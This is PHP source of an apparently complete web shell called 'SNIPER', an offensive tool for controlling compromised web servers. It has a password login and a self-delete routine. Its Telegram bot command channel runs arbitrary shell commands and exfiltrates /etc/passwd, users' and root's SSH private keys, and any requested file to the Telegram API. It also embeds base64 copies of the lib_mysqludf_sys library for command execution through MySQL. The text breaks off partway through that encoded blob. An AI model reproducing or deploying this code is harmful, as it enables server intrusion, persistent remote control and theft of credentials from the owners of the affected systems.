<?php
session_start();

// ==================== CONFIG ====================
define('SHELL_NAME', 'SNIPER');
define('SHELL_VERSION', 'SNIPER');
define('SHELL_VER', 'v4.3-ARMORY');
define('AUTH_PASSWORD', 'Hello@123'); 

// ==================== AUTH ====================
if (isset($_GET['logout'])) {
    session_destroy();
    header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
    exit;
}

// ==================== SELF DESTRUCT (auth required) ====================
if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' && isset($_POST['self_destruct'])) {
    if (empty($_SESSION['sniper_auth'])) {
        http_response_code(403);
        die('Unauthorized');
    }
    $self_path = __FILE__;
    $deleted = @unlink($self_path);
    @session_destroy();
    http_response_code($deleted ? 200 : 500);
    die('<!DOCTYPE html><html><head><meta charset="utf-8"><title>SNIPER — Terminated</title>'
       . '<style>body{background:#050505;color:#e0e0e0;font-family:monospace;display:flex;align-items:center;justify-content:center;height:100vh;margin:0}'
       . '.box{border:1px solid #ff0033;border-radius:8px;padding:40px 60px;text-align:center;box-shadow:0 0 40px rgba(255,0,51,.2)}'
       . 'h1{color:#ff0033;letter-spacing:6px;margin:0 0 12px}p{color:#777;font-size:.85rem}.ok{color:#00e676}</style></head><body>'
       . '<div class="box"><h1>☠ SNIPER TERMINATED</h1>'
       . ($deleted
           ? '<p class="ok">Shell file deleted successfully.<br>' . htmlspecialchars($self_path) . '</p>'
           : '<p style="color:#ff0033">Could not delete shell file (permission denied).<br>' . htmlspecialchars($self_path) . '</p>')
       . '<p>Session destroyed. This page is now dead.</p></div></body></html>');
}

if (isset($_POST['login_password'])) {
    if ($_POST['login_password'] === AUTH_PASSWORD) {
        $_SESSION['sniper_auth'] = true;
        header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
        exit;
    } else {
        $login_error = 'Invalid password';
    }
}

// ==================== TELEGRAM C2 SHARED HELPERS ====================
if (!function_exists('sniper_tg_api')) {
    function sniper_tg_api(string $token, string $method, array $data = []): array {
        $url = 'https://api.telegram.org/bot' . $token . '/' . $method;
        $raw = false;
        if (function_exists('curl_init')) {
            $ch = curl_init($url);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $data,
                CURLOPT_CONNECTTIMEOUT => 10,
                CURLOPT_TIMEOUT => 60,
                CURLOPT_SSL_VERIFYPEER => false,
            ]);
            $raw = curl_exec($ch);
            curl_close($ch);
        }
        if ($raw === false || $raw === null || $raw === '') {
            $ctx = stream_context_create(['http' => [
                'method' => 'POST',
                'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
                'content' => http_build_query($data),
                'timeout' => 60,
                'ignore_errors' => true,
            ]]);
            $raw = @file_get_contents($url, false, $ctx);
        }
        $j = json_decode((string)$raw, true);
        return is_array($j) ? $j : ['ok' => false, 'description' => 'no/bad response from telegram'];
    }
}
if (!function_exists('sniper_tg_send')) {
    function sniper_tg_send(string $token, string $chat, string $text): array {
        $text = ($text !== '') ? $text : '(empty)';
        $len = strlen($text);
        $off = 0;
        $msgs = 0;
        while ($off < $len) {
            if ($msgs >= 20) return ['ok' => true, 'note' => 'stopped at 20 messages'];
            $chunk = function_exists('mb_strcut') ? mb_strcut($text, $off, 3900, 'UTF-8') : substr($text, $off, 3900);
            $off += strlen($chunk);
            $msgs++;
            $res = sniper_tg_api($token, 'sendMessage', [
                'chat_id' => $chat,
                'text' => $chunk,
                'disable_web_page_preview' => 'true',
            ]);
            if (empty($res['ok'])) return $res;
        }
        return ['ok' => true, 'messages' => $msgs];
    }
}
if (!function_exists('sniper_tg_senddoc')) {
    function sniper_tg_senddoc(string $token, string $chat, string $path, string $caption = ''): array {
        if (!@is_file($path) || !@is_readable($path)) return ['ok' => false, 'description' => 'unreadable: ' . $path];
        if (function_exists('curl_init') && class_exists('CURLFile')) {
            $ch = curl_init('https://api.telegram.org/bot' . $token . '/sendDocument');
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => [
                    'chat_id' => $chat,
                    'document' => new CURLFile($path, 'application/octet-stream', basename($path)),
                    'caption' => substr($caption, 0, 900),
                ],
                CURLOPT_CONNECTTIMEOUT => 15,
                CURLOPT_TIMEOUT => 300,
                CURLOPT_SSL_VERIFYPEER => false,
            ]);
            $raw = curl_exec($ch);
            curl_close($ch);
            $j = json_decode((string)$raw, true);
            return is_array($j) ? $j : ['ok' => false, 'description' => 'bad telegram response'];
        }
        // multipart fallback (no curl ext)
        $b = '----sniper' . bin2hex(random_bytes(8));
        $body = '';
        foreach (['chat_id' => $chat, 'caption' => substr($caption, 0, 900)] as $k => $v) {
            $body .= "--{$b}\r\nContent-Disposition: form-data; name=\"{$k}\"\r\n\r\n{$v}\r\n";
        }
        $fc = @file_get_contents($path);
        if ($fc === false) return ['ok' => false, 'description' => 'read fail'];
        $body .= "--{$b}\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" . basename($path) . "\"\r\nContent-Type: application/octet-stream\r\n\r\n{$fc}\r\n--{$b}--\r\n";
        $ctx = stream_context_create(['http' => [
            'method' => 'POST',
            'header' => "Content-Type: multipart/form-data; boundary={$b}\r\n",
            'content' => $body,
            'timeout' => 300,
        ]]);
        $raw = @file_get_contents('https://api.telegram.org/bot' . $token . '/sendDocument', false, $ctx);
        $j = json_decode((string)$raw, true);
        return is_array($j) ? $j : ['ok' => false, 'description' => 'no telegram response'];
    }
}

// ==================== TELEGRAM C2 POLLER (CLI mode: php -f shell.php -- --tg-poll) ====================
if (PHP_SAPI === 'cli' && in_array('--tg-poll', (array)($argv ?? []), true)) {
    $tgCfgFile = __FILE__ . '.tg';
    $tgCfg = @is_file($tgCfgFile) ? json_decode((string)@file_get_contents($tgCfgFile), true) : null;
    if (!is_array($tgCfg) || empty($tgCfg['token']) || empty($tgCfg['chat_id'])) {
        fwrite(STDERR, "sniper tg-poll: no config (run SETUP from web ui first)\n");
        exit(1);
    }
    $tgCfg['pid'] = getmypid();
    @file_put_contents($tgCfgFile, json_encode($tgCfg));
    @chmod($tgCfgFile, 0600);
    $tgToken = (string)$tgCfg['token'];
    $tgChat = (string)$tgCfg['chat_id'];
    sniper_tg_send($tgToken, $tgChat, "\xF0\x9F\xA4\x96 SNIPER " . SHELL_VER . " bot online (pid " . getmypid() . ")\nhost: " . php_uname('n') . "\n/help for commands");
    while (true) {
        if (!@is_file($tgCfgFile)) exit(0); // token removed -> die
        $tgCfg = json_decode((string)@file_get_contents($tgCfgFile), true);
        if (!is_array($tgCfg) || empty($tgCfg['token'])) exit(0);
        $offset = (int)($tgCfg['offset'] ?? 0);
        $upd = sniper_tg_api($tgToken, 'getUpdates', ['offset' => $offset, 'timeout' => 25, 'allowed_updates' => '["message"]']);
        if (empty($upd['ok'])) { sleep(5); continue; }
        foreach (($upd['result'] ?? []) as $u) {
            $tgCfg['offset'] = (int)$u['update_id'] + 1;
            @file_put_contents($tgCfgFile, json_encode($tgCfg));
            $msg = $u['message'] ?? null;
            if (!$msg) continue;
            if ((string)($msg['chat']['id'] ?? '') !== $tgChat) continue; // only owner
            $text = trim((string)($msg['text'] ?? ''));
            if ($text === '') continue;
            $cmd = strtolower((string)(strtok($text, ' ') ?: ''));
            $arg = trim((string)substr($text, strlen($cmd)));
            if ($cmd === '/stop' || $cmd === '/kill') {
                sniper_tg_send($tgToken, $tgChat, "\xF0\x9F\x91\x8B bot stopped.");
                exit(0);
            } elseif ($cmd === '/id') {
                sniper_tg_send($tgToken, $tgChat, 'chat_id: ' . $tgChat);
            } elseif ($cmd === '/help' || $cmd === '/start') {
                sniper_tg_send($tgToken, $tgChat,
                    "SNIPER C2 \xE2\x80\x94 commands:\n"
                    . "/exec <cmd> \xE2\x80\x94 run shell command\n"
                    . "/sysinfo \xE2\x80\x94 system info\n"
                    . "/loot \xE2\x80\x94 quick loot (passwd + ssh keys)\n"
                    . "/download <path> \xE2\x80\x94 send any file\n"
                    . "/id \xE2\x80\x94 show chat id\n"
                    . "/stop \xE2\x80\x94 kill bot");
            } elseif ($cmd === '/exec') {
                if ($arg === '') { sniper_tg_send($tgToken, $tgChat, 'usage: /exec ls -la'); continue; }
                $o = @shell_exec($arg . ' 2>&1');
                sniper_tg_send($tgToken, $tgChat, '$ ' . $arg . "\n" . (($o === null || trim($o) === '') ? '(no output)' : $o));
            } elseif ($cmd === '/sysinfo') {
                $t = "host: " . php_uname('n') . "\nos: " . php_uname('s r') . ' (' . php_uname('m') . ")\n";
                $t .= "ip: " . trim((string)@shell_exec('hostname -I 2>/dev/null')) . "\n";
                $t .= "uptime: " . trim((string)@shell_exec('uptime 2>/dev/null')) . "\n";
                $t .= "users: " . trim((string)@shell_exec('who 2>/dev/null')) . "\n";
                $t .= "ports:\n" . (string)@shell_exec('ss -tlnp 2>/dev/null | head -15');
                sniper_tg_send($tgToken, $tgChat, $t);
            } elseif ($cmd === '/loot') {
                $ph = @file_get_contents('/etc/passwd');
                if ($ph !== false) sniper_tg_send($tgToken, $tgChat, "== /etc/passwd ==\n" . $ph);
                foreach (glob('/home/*/.ssh/id_*') ?: [] as $k) sniper_tg_senddoc($tgToken, $tgChat, $k, 'ssh key: ' . $k);
                foreach (glob('/root/.ssh/id_*') ?: [] as $k) sniper_tg_senddoc($tgToken, $tgChat, $k, 'ssh key: ' . $k);
                sniper_tg_send($tgToken, $tgChat, "loot done. use /download <path> for more.");
            } elseif ($cmd === '/download') {
                if ($arg === '') { sniper_tg_send($tgToken, $tgChat, 'usage: /download /etc/passwd'); continue; }
                $r = sniper_tg_senddoc($tgToken, $tgChat, $arg, $arg);
                sniper_tg_send($tgToken, $tgChat, !empty($r['ok']) ? 'sent: ' . $arg : 'fail: ' . ($r['description'] ?? json_encode($r)));
            } else {
                sniper_tg_send($tgToken, $tgChat, 'unknown command \xE2\x80\x94 /help');
            }
        }
    }
    exit(0);
}

// ==================== UDF BLOB HELPER (shared: mysqludf tool + tgc2 dbrce) ====================
if (!function_exists('sniper_udf_blob')) {
    function sniper_udf_blob(string $arch): string {
        static $cache = [];
        if (!isset($cache[$arch])) {
            $b64 = ($arch === '32') ? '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' : 'f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAA0AwAAAAAAABAAAAAAAAAAOgYAAAAAAAAAAAAAEAAOAAFAEAAGgAZAAEAAAAFAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAFBUAAAAAAAAUFQAAAAAAAAAAIAAAAAAAAQAAAAYAAAAYFQAAAAAAABgVIAAAAAAAGBUgAAAAAABwAgAAAAAAAIACAAAAAAAAAAAgAAAAAAACAAAABgAAAEAVAAAAAAAAQBUgAAAAAABAFSAAAAAAAJABAAAAAAAAkAEAAAAAAAAIAAAAAAAAAFDldGQEAAAAZBIAAAAAAABkEgAAAAAAAGQSAAAAAAAAnAAAAAAAAACcAAAAAAAAAAQAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAlAAAAKwAAABUAAAAFAAAAKAAAAB4AAAAAAAAAAAAAAAYAAAAAAAAADAAAAAAAAAAHAAAAKgAAAAkAAAAhAAAAAAAAAAAAAAAnAAAACwAAACIAAAAYAAAAJAAAAA4AAAAAAAAABAAAAB0AAAAWAAAAAAAAABMAAAAAAAAAAAAAABIAAAAjAAAAEAAAACUAAAAaAAAADwAAAAAAAAAAAAAAAAAAAAAAAAAbAAAAAAAAAAMAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAApAAAAFAAAAAAAAAAZAAAAIAAAAAAAAAAKAAAAEQAAAAAAAAAAAAAAAAAAAAAAAAANAAAAJgAAABcAAAAAAAAACAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAHwAAABwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAIAAAAAAAAAEQAAABQAAAACAAAABwAAAIAIA0mRGcTJPaRAA5gEaIMUAAAAFgAAABcAAAAZAAAAGwAAAB0AAAAgAAAAIgAAAAAAAAAjAAAAAAAAACQAAAAlAAAAJwAAACkAAAAqAAAAAAAAAM4swLpnPHaQ69PvDnhyJ4i5jfEO2HFYHMHi996oaL4Su+OSfH6Lks0ecGapw/m/unRbsHM3GXTsQ0XV7MWmLBzDE4r/Nqxorjuf1KCsc9HFJWgbMgtZEf6rX74SAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAMACQCgCwAAAAAAAAAAAAAAAAAAAQAAACAAAAAAAAAAAAAAAAAAAAAAAAAAJQAAACAAAAAAAAAAAAAAAAAAAAAAAAAA4AAAABIAAAAAAAAAAAAAAN4BAAAAAAAAeQEAABIAAAAAAAAAAAAAAHcAAAAAAAAAugAAABIAAAAAAAAAAAAAADUEAAAAAAAA9QAAABIAAAAAAAAAAAAAAMIBAAAAAAAAngEAABIAAAAAAAAAAAAAANkAAAAAAAAA+wAAABIAAAAAAAAAAAAAAAUAAAAAAAAAFgAAACIAAAAAAAAAAAAAAP4AAAAAAAAAzwAAABIAAAAAAAAAAAAAAK0AAAAAAAAAiAEAABIAAAAAAAAAAAAAAIAAAAAAAAAAqwEAABIAAAAAAAAAAAAAACUBAAAAAAAAEAEAABIAAAAAAAAAAAAAANwAAAAAAAAAxwAAABIAAAAAAAAAAAAAAMIAAAAAAAAAtQAAABIAAAAAAAAAAAAAAMwCAAAAAAAA7QAAABIAAAAAAAAAAAAAAOgCAAAAAAAA5wAAABIAAAAAAAAAAAAAAJsAAAAAAAAAwgAAABIAAAAAAAAAAAAAACgAAAAAAAAAgAEAABIACwB6EAAAAAAAAG4AAAAAAAAAdQAAABIACwCnDQAAAAAAAAEAAAAAAAAAEAAAABIADAB4EQAAAAAAAAAAAAAAAAAAPwEAABIACwAaEAAAAAAAAC0AAAAAAAAAHwEAABIACQCgCwAAAAAAAAAAAAAAAAAAwwEAABAA8f+IFyAAAAAAAAAAAAAAAAAAlgAAABIACwCrDQAAAAAAAAEAAAAAAAAAcAEAABIACwBmEAAAAAAAABQAAAAAAAAAzwEAABAA8f+YFyAAAAAAAAAAAAAAAAAAVgAAABIACwClDQAAAAAAAAEAAAAAAAAAAgEAABIACwAuDwAAAAAAACkAAAAAAAAAowEAABIACwD3EAAAAAAAAEEAAAAAAAAAOQAAABIACwCkDQAAAAAAAAEAAAAAAAAAMgEAABIACwDqDwAAAAAAADAAAAAAAAAAvAEAABAA8f+IFyAAAAAAAAAAAAAAAAAAZQAAABIACwCmDQAAAAAAAAEAAAAAAAAAJQEAABIACwCADwAAAAAAAGoAAAAAAAAAhQAAABIACwCoDQAAAAAAAAMAAAAAAAAAFwEAABIACwBXDwAAAAAAACkAAAAAAAAAVQEAABIACwBHEAAAAAAAAB8AAAAAAAAAqQAAABIACwCsDQAAAAAAAJoAAAAAAAAAjwEAABIACwDoEAAAAAAAAA8AAAAAAAAA1wAAABIACwBGDgAAAAAAAOgAAAAAAAAAAF9fZ21vbl9zdGFydF9fAF9maW5pAF9fY3hhX2ZpbmFsaXplAF9Kdl9SZWdpc3RlckNsYXNzZXMAbGliX215c3FsdWRmX3N5c19pbmZvX2RlaW5pdABzeXNfZ2V0X2RlaW5pdABzeXNfZXhlY19kZWluaXQAc3lzX2V2YWxfZGVpbml0AHN5c19iaW5ldmFsX2luaXQAc3lzX2JpbmV2YWxfZGVpbml0AHN5c19iaW5ldmFsAGZvcmsAc3lzY29uZgBtbWFwAHN0cm5jcHkAd2FpdHBpZABzeXNfZXZhbABtYWxsb2MAcG9wZW4AcmVhbGxvYwBmZ2V0cwBwY2xv